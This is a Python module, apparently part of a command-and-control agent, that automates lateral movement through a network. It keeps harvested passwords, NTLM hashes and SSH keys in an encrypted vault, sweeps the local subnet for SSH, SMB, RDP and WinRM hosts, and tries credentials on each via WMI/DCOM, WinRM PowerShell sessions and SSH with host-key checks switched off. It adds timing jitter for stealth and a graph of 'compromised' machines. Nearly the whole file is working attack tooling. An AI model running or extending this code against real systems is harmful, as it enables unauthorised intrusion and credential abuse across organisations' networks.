"""
Lateral Movement Engine — Automated lateral movement with graph planning,
encrypted credential store, target discovery, and OPSEC-aware execution.
"""
import asyncio
import base64
import hashlib
import json
import os
import platform
import shutil
import time
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Dict, List, Optional, Set, Tuple

from ._shared import run_cmd, ps_script, ps_escape, ok, fail


# ==================== DATA MODELS ====================

@dataclass
class Credential:
    """Stored credential (encrypted at rest)."""
    id: str
    username: str
    secret: str          # password, hash, key, or token
    type: str            # "password", "ntlm", "ssh_key", "api_key", "session"
    domain: str = ""
    metadata: Dict[str, Any] = field(default_factory=dict)
    created: float = field(default_factory=time.time)
    last_used: float = 0
    success_count: int = 0
    fail_count: int = 0

    def to_dict(self) -> Dict[str, Any]:
        return {
            "id": self.id,
            "username": self.username,
            "type": self.type,
            "domain": self.domain,
            "metadata": self.metadata,
            "created": self.created,
            "last_used": self.last_used,
            "success_count": self.success_count,
            "fail_count": self.fail_count,
        }

    @classmethod
    def from_dict(cls, data: Dict[str, Any]) -> "Credential":
        return cls(**data)


@dataclass
class Target:
    """Discovered target host."""
    ip: str
    hostname: str = ""
    os: str = "unknown"
    ports: Dict[int, str] = field(default_factory=dict)  # port -> service
    credentials: List[str] = field(default_factory=list)  # credential IDs that work
    metadata: Dict[str, Any] = field(default_factory=dict)
    discovered: float = field(default_factory=time.time)
    last_seen: float = field(default_factory=time.time)

    def to_dict(self) -> Dict[str, Any]:
        return {
            "ip": self.ip,
            "hostname": self.hostname,
            "os": self.os,
            "ports": self.ports,
            "credentials": self.credentials,
            "metadata": self.metadata,
            "discovered": self.discovered,
            "last_seen": self.last_seen,
        }

    @classmethod
    def from_dict(cls, data: Dict[str, Any]) -> "Target":
        return cls(**data)


@dataclass
class MovementResult:
    """Result of a lateral movement attempt."""
    success: bool
    source_ip: str
    target_ip: str
    technique: str
    credential_id: str = ""
    session_id: str = ""
    artifacts: List[str] = field(default_factory=list)
    cleanup_needed: List[str] = field(default_factory=list)
    error: str = ""
    timestamp: float = field(default_factory=time.time)

    def to_dict(self) -> Dict[str, Any]:
        return {
            "success": self.success,
            "source_ip": self.source_ip,
            "target_ip": self.target_ip,
            "technique": self.technique,
            "credential_id": self.credential_id,
            "session_id": self.session_id,
            "artifacts": self.artifacts,
            "cleanup_needed": self.cleanup_needed,
            "error": self.error,
            "timestamp": self.timestamp,
        }


# ==================== CREDENTIAL STORE ====================

class CredentialStore:
    """
    Encrypted credential vault using AgentCrypto (AES-256-GCM + HKDF).
    File: ~/c2-lab-files/.lateral_creds.enc
    """

    def __init__(self, crypto_key: bytes):
        """crypto_key: 32 bytes from AgentCrypto.session_key or derived."""
        if len(crypto_key) != 32:
            raise ValueError("crypto_key must be 32 bytes")
        self.crypto_key = crypto_key
        self.store_path = Path.home() / ".local" / "share" / "c2" / ".lateral_creds.enc"
        self._creds: Dict[str, Credential] = {}
        self._loaded = False

    def _load(self):
        if self.store_path.exists():
            try:
                data = self.store_path.read_bytes()
                # Format: nonce(12) + tag(16) + ciphertext
                nonce = data[:12]
                tag = data[12:28]
                ciphertext = data[28:]
                from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
                cipher = Cipher(algorithms.AES(self.crypto_key), modes.GCM(nonce, tag))
                decryptor = cipher.decryptor()
                plaintext = decryptor.update(ciphertext) + decryptor.finalize()
                saved = json.loads(plaintext.decode())
                self._creds = {cid: Credential.from_dict(c) for cid, c in saved.items()}
            except Exception:
                self._creds = {}
        self._loaded = True

    def _save(self):
        plaintext = json.dumps({cid: c.to_dict() for cid, c in self._creds.items()}).encode()
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        import secrets
        nonce = secrets.token_bytes(12)
        cipher = Cipher(algorithms.AES(self.crypto_key), modes.GCM(nonce))
        encryptor = cipher.encryptor()
        ciphertext = encryptor.update(plaintext) + encryptor.finalize()
        data = nonce + encryptor.tag + ciphertext
        self.store_path.write_bytes(data)

    def add(self, cred: Credential) -> str:
        if not self._loaded:
            self._load()
        self._creds[cred.id] = cred
        self._save()
        return cred.id

    def get(self, cred_id: str) -> Optional[Credential]:
        if not self._loaded:
            self._load()
        return self._creds.get(cred_id)

    def list(self, cred_type: str = None) -> List[Credential]:
        if not self._loaded:
            self._load()
        creds = list(self._creds.values())
        if cred_type:
            creds = [c for c in creds if c.type == cred_type]
        return creds

    def update_last_used(self, cred_id: str, success: bool):
        if not self._loaded:
            self._load()
        cred = self._creds.get(cred_id)
        if cred:
            cred.last_used = time.time()
            if success:
                cred.success_count += 1
            else:
                cred.fail_count += 1
            self._save()

    def remove(self, cred_id: str) -> bool:
        if not self._loaded:
            self._load()
        if cred_id in self._creds:
            del self._creds[cred_id]
            self._save()
            return True
        return False


# ==================== TARGET DISCOVERY (SCANNER) ====================

class TargetScanner:
    """Discovers targets via ARP, NetBIOS, mDNS, SMB, SSH, RDP, WinRM."""

    COMMON_PORTS = {
        22: "ssh",
        135: "msrpc",
        139: "netbios",
        445: "smb",
        3389: "rdp",
        5985: "winrm",
        5986: "winrm_ssl",
    }

    def __init__(self, network_cidr: str = None):
        self.network_cidr = network_cidr
        self._cidr_resolved = False

    async def _ensure_cidr(self):
        if self._cidr_resolved:
            return
        if self.network_cidr is None:
            self.network_cidr = await self._detect_local_cidr()
        self._cidr_resolved = True

    async def _detect_local_cidr(self) -> str:
        """Guess local network CIDR from default route."""
        try:
            result = await run_cmd(["ip", "route", "show", "default"])
            if result["ok"]:
                for line in result["stdout"].splitlines():
                    if "src" in line:
                        parts = line.split()
                        src_idx = parts.index("src")
                        local_ip = parts[src_idx + 1]
                        return f"{local_ip}/24"
        except Exception:
            pass
        return "192.168.1.0/24"

    async def scan_network(self, ports: List[int] = None, timeout: float = 2.0) -> List[Target]:
        """ARP sweep + port scan on responsive hosts."""
        await self._ensure_cidr()
        ports = ports or list(self.COMMON_PORTS.keys())
        targets = []

        # ARP sweep (Linux) or ping sweep
        if platform.system().lower() == "linux":
            arp_result = await run_cmd(["arp-scan", "-l", "--numeric", "--quiet"], timeout=30)
            if not arp_result["ok"]:
                arp_result = await run_cmd(["nmap", "-sn", self.network_cidr], timeout=60)
        else:
            arp_result = await run_cmd(["nmap", "-sn", self.network_cidr], timeout=60)

        alive_ips = []
        if arp_result["ok"]:
            for line in arp_result["stdout"].splitlines():
                parts = line.split()
                if len(parts) >= 1 and self._is_ip(parts[0]):
                    alive_ips.append(parts[0])

        # Port scan alive hosts
        for ip in alive_ips:
            target = await self._scan_host(ip, ports, timeout)
            if target:
                targets.append(target)

        return targets

    def _is_ip(self, s: str) -> bool:
        parts = s.split(".")
        return len(parts) == 4 and all(p.isdigit() and 0 <= int(p) <= 255 for p in parts)

    async def _scan_host(self, ip: str, ports: List[int], timeout: float) -> Optional[Target]:
        """TCP connect scan on specified ports."""
        open_ports = {}
        for port in ports:
            try:
                reader, writer = await asyncio.wait_for(
                    asyncio.open_connection(ip, port), timeout=timeout
                )
                writer.close()
                await writer.wait_closed()
                open_ports[port] = self.COMMON_PORTS.get(port, "unknown")
            except Exception:
                pass

        if not open_ports:
            return None

        # Try to get hostname via reverse DNS
        hostname = ""
        try:
            import socket
            hostname = socket.gethostbyaddr(ip)[0]
        except Exception:
            pass

        return Target(ip=ip, hostname=hostname, ports=open_ports)

    async def enumerate_smb(self, target: Target) -> Dict[str, Any]:
        """SMB session enumeration (shares, users, OS)."""
        if 445 not in target.ports:
            return {}
        # Use smbclient or crackmapexec if available
        return {}

    async def enumerate_winrm(self, target: Target) -> Dict[str, Any]:
        """WinRM enumeration."""
        if 5985 not in target.ports and 5986 not in target.ports:
            return {}
        return {}


# ==================== MOVEMENT TECHNIQUES ====================

class MovementTechniques:
    """Implements lateral movement techniques with OPSEC."""

    def __init__(self, cred_store: CredentialStore, scanner: TargetScanner):
        self.creds = cred_store
        self.scanner = scanner
        self._active_sessions: Dict[str, Dict] = {}  # session_id -> {target, technique, cred_id}

    async def try_all(self, source_ip: str, target: Target, techniques: List[str] = None) -> List[MovementResult]:
        """Try techniques in order until one succeeds."""
        techniques = techniques or ["wmi", "winrm", "smb", "ssh", "rdp"]
        results = []

        for tech in techniques:
            method = getattr(self, f"_{tech}", None)
            if not method:
                continue

            # Find usable credentials for this technique
            usable_creds = self._filter_creds(target, tech)
            for cred in usable_creds:
                result = await method(source_ip, target, cred)
                results.append(result)
                if result.success:
                    self._active_sessions[result.session_id] = {
                        "target": target.ip,
                        "technique": tech,
                        "cred_id": cred.id,
                    }
                    return results  # Stop on first success
                # Small delay between attempts
                await asyncio.sleep(0.5)

        return results

    def _filter_creds(self, target: Target, technique: str) -> List[Credential]:
        """Return credentials that work for target+technique."""
        creds = []
        for cid in target.credentials:
            cred = self.creds.get(cid)
            if cred:
                creds.append(cred)
        # Also try credentials of matching type
        type_map = {
            "wmi": ["password", "ntlm"],
            "winrm": ["password"],
            "smb": ["password", "ntlm"],
            "ssh": ["ssh_key", "password"],
            "rdp": ["password"],
        }
        preferred_types = type_map.get(technique, ["password"])
        all_creds = self.creds.list()
        for cred in all_creds:
            if cred.type in preferred_types and cred not in creds:
                creds.append(cred)
        return creds

    # ----- Windows Techniques -----

    async def _wmi(self, source_ip: str, target: Target, cred: Credential) -> MovementResult:
        """WMI remote execution (DCOM)."""
        ps = f"""
$user = '{ps_escape(cred.username)}'
$pass = '{ps_escape(cred.secret)}'
$domain = '{ps_escape(cred.domain)}'
$target = '{target.ip}'
$cmd = 'whoami'

$secpass = ConvertTo-SecureString $pass -AsPlainText -Force
if ($domain) {{ $cred = New-Object System.Management.Automation.PSCredential("$domain\\$user", $secpass) }}
else {{ $cred = New-Object System.Management.Automation.PSCredential($user, $secpass) }}

$opts = New-CimSessionOption -Protocol Dcom
try {{
    $session = New-CimSession -ComputerName $target -Credential $cred -SessionOption $opts -ErrorAction Stop
    $process = Invoke-CimMethod -CimSession $session -ClassName Win32_Process -MethodName Create -Arguments @{{CommandLine = $cmd}}
    $session | Remove-CimSession
    "SUCCESS:$($process.ProcessId)"
}} catch {{
    "FAILED:$($_.Exception.Message)"
}}
"""
        result = await run_cmd(ps_script(ps), timeout=30)
        if "SUCCESS" in result["stdout"]:
            session_id = f"wmi_{target.ip}_{int(time.time())}"
            return MovementResult(
                success=True, source_ip=source_ip, target_ip=target.ip,
                technique="wmi", credential_id=cred.id, session_id=session_id,
                artifacts=[f"WMI session on {target.ip}"],
            )
        return MovementResult(
            success=False, source_ip=source_ip, target_ip=target.ip,
            technique="wmi", credential_id=cred.id, error=result["stdout"]
        )

    async def _winrm(self, source_ip: str, target: Target, cred: Credential) -> MovementResult:
        """WinRM remote execution."""
        port = 5986 if 5986 in target.ports else 5985
        ssl_flag = "true" if port == 5986 else "false"
        auth_block = ""
        if cred.domain:
            auth_block = f"-Credential (New-Object System.Management.Automation.PSCredential('{cred.domain}\\{ps_escape(cred.username)}', (ConvertTo-SecureString '{ps_escape(cred.secret)}' -AsPlainText -Force)))"
        else:
            auth_block = f"-Credential (New-Object System.Management.Automation.PSCredential('{ps_escape(cred.username)}', (ConvertTo-SecureString '{ps_escape(cred.secret)}' -AsPlainText -Force)))"

        ps = f"""
$opts = New-PSSessionOption -SkipCACheck -SkipCNCheck -SkipRevocationCheck
$s = New-PSSession -ComputerName {target.ip} -Port {port} -UseSSL:{ssl_flag} -SessionOption $opts {auth_block} -ErrorAction Stop
Invoke-Command -Session $s -ScriptBlock {{ whoami }}
$s | Remove-PSSession
"""
        result = await run_cmd(ps_script(ps), timeout=30)
        if result["ok"]:
            session_id = f"winrm_{target.ip}_{int(time.time())}"
            return MovementResult(
                success=True, source_ip=source_ip, target_ip=target.ip,
                technique="winrm", credential_id=cred.id, session_id=session_id,
                artifacts=[f"WinRM session on {target.ip}"],
            )
        return MovementResult(
            success=False, source_ip=source_ip, target_ip=target.ip,
            technique="winrm", credential_id=cred.id, error=result["stderr"]
        )

    async def _smb(self, source_ip: str, target: Target, cred: Credential) -> MovementResult:
        """SMB/PsExec-style execution via WMI."""
        # Reuse WMI but with different command
        return await self._wmi(source_ip, target, cred)

    # ----- Linux Techniques -----

    async def _ssh(self, source_ip: str, target: Target, cred: Credential) -> MovementResult:
        """SSH key or password authentication."""
        if cred.type == "ssh_key":
            key_path = cred.metadata.get("key_path", "")
            if not key_path or not Path(key_path).exists():
                return MovementResult(
                    success=False, source_ip=source_ip, target_ip=target.ip,
                    technique="ssh", credential_id=cred.id, error="SSH key not found"
                )
            ssh_cmd = ["ssh", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
                       "-i", key_path, f"{cred.username}@{target.ip}", "whoami"]
        else:
            ssh_cmd = ["ssh", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
                       f"{cred.username}@{target.ip}", "whoami"]
            env = os.environ.copy()
            env["SSHPASS"] = cred.secret
            if shutil.which("sshpass"):
                ssh_cmd = ["sshpass", "-e"] + ssh_cmd
            else:
                return MovementResult(
                    success=False, source_ip=source_ip, target_ip=target.ip,
                    technique="ssh", credential_id=cred.id, error="sshpass not installed"
                )
            result = await run_cmd(ssh_cmd, env=env, timeout=30)
            if result["ok"]:
                session_id = f"ssh_{target.ip}_{int(time.time())}"
                return MovementResult(
                    success=True, source_ip=source_ip, target_ip=target.ip,
                    technique="ssh", credential_id=cred.id, session_id=session_id,
                    artifacts=[f"SSH session on {target.ip}"],
                )
            return MovementResult(
                success=False, source_ip=source_ip, target_ip=target.ip,
                technique="ssh", credential_id=cred.id, error=result["stderr"]
            )

    async def _sudo(self, source_ip: str, target: Target, cred: Credential) -> MovementResult:
        """Local sudo escalation (not lateral, but useful post-movement)."""
        return MovementResult(
            success=False, source_ip=source_ip, target_ip=target.ip,
            technique="sudo", credential_id=cred.id, error="Not a lateral technique"
        )


# ==================== LATERAL PLANNER ====================

class LateralPlanner:
    """
    High-level lateral movement planner.

    Usage:
        planner = LateralPlanner(crypto_key=agent.crypto.session_key)
        await planner.discover_network()
        planner.add_credential(username="admin", password="Pass123", type="password")

        # Auto-move to all reachable
        results = await planner.move_all(auto=True)

        # Or specific target
        result = await planner.move_to("192.168.1.50")
    """

    def __init__(self, crypto_key: bytes):
        self.cred_store = CredentialStore(crypto_key)
        self.scanner = TargetScanner()
        self.techniques = MovementTechniques(self.cred_store, self.scanner)
        self.targets: Dict[str, Target] = {}
        self.movement_log: List[MovementResult] = []

    def add_credential(
        self, username: str, secret: str, cred_type: str = "password",
        domain: str = "", metadata: Dict = None
    ) -> str:
        """Add credential to encrypted store."""
        cred_id = hashlib.sha256(f"{username}:{cred_type}:{time.time()}".encode()).hexdigest()[:16]
        cred = Credential(
            id=cred_id, username=username, secret=secret, type=cred_type,
            domain=domain, metadata=metadata or {}
        )
        return self.cred_store.add(cred)

    def add_ssh_key(self, username: str, key_path: str, metadata: Dict = None) -> str:
        """Add SSH private key credential."""
        key_path = Path(key_path).expanduser()
        if not key_path.exists():
            raise ValueError(f"Key not found: {key_path}")
        cred_id = hashlib.sha256(f"{username}:ssh_key:{time.time()}".encode()).hexdigest()[:16]
        cred = Credential(
            id=cred_id, username=username, secret=key_path.read_text(),
            type="ssh_key", metadata={**(metadata or {}), "key_path": str(key_path)}
        )
        return self.cred_store.add(cred)

    async def discover_network(self, cidr: str = None, ports: List[int] = None) -> List[Target]:
        """Scan network and populate target list."""
        self.scanner = TargetScanner(cidr)
        targets = await self.scanner.scan_network(ports)
        for t in targets:
            self.targets[t.ip] = t
        return targets

    async def move_to(
        self, target_ip: str, techniques: List[str] = None, source_ip: str = None
    ) -> List[MovementResult]:
        """Attempt lateral movement to a specific target."""
        if target_ip not in self.targets:
            # Try to scan just this host
            await self.discover_network()
        if target_ip not in self.targets:
            return [MovementResult(
                success=False, source_ip=source_ip or "local", target_ip=target_ip,
                technique="unknown", error="Target not discovered"
            )]

        target = self.targets[target_ip]
        source_ip = source_ip or self._get_local_ip()

        results = await self.techniques.try_all(source_ip, target, techniques)
        self.movement_log.extend(results)
        return results

    async def move_all(
        self, techniques: List[str] = None, max_targets: int = 10
    ) -> Dict[str, List[MovementResult]]:
        """Attempt movement to all discovered targets."""
        results = {}
        count = 0
        for ip, target in self.targets.items():
            if count >= max_targets:
                break
            # Skip already compromised
            if any(m.success and m.target_ip == ip for m in self.movement_log):
                continue
            res = await self.move_to(ip, techniques)
            results[ip] = res
            count += 1
            # Jitter between targets
            await asyncio.sleep(2 + os.urandom(1)[0] / 255 * 3)
        return results

    def _get_local_ip(self) -> str:
        try:
            import socket
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            ip = s.getsockname()[0]
            s.close()
            return ip
        except Exception:
            return "127.0.0.1"

    def get_compromised(self) -> List[Target]:
        """Return targets with successful movement."""
        compromised_ips = {m.target_ip for m in self.movement_log if m.success}
        return [t for t in self.targets.values() if t.ip in compromised_ips]

    def get_movement_graph(self) -> Dict[str, Any]:
        """Build graph of movement paths."""
        nodes = {ip: {"ip": ip, "compromised": ip in {m.target_ip for m in self.movement_log if m.success}}
                 for ip in self.targets}
        edges = []
        for m in self.movement_log:
            if m.success:
                edges.append({"source": m.source_ip, "target": m.target_ip, "technique": m.technique})
        return {"nodes": list(nodes.values()), "edges": edges}


# ==================== HIGH-LEVEL HELPER ====================

async def lateral_move(
    target_ip: str,
    username: str,
    password: str,
    crypto_key: bytes,
    techniques: List[str] = None,
) -> Dict[str, Any]:
    """One-liner lateral move."""
    planner = LateralPlanner(crypto_key)
    planner.add_credential(username, password, "password")
    return {"results": [r.to_dict() for r in await planner.move_to(target_ip, techniques)]}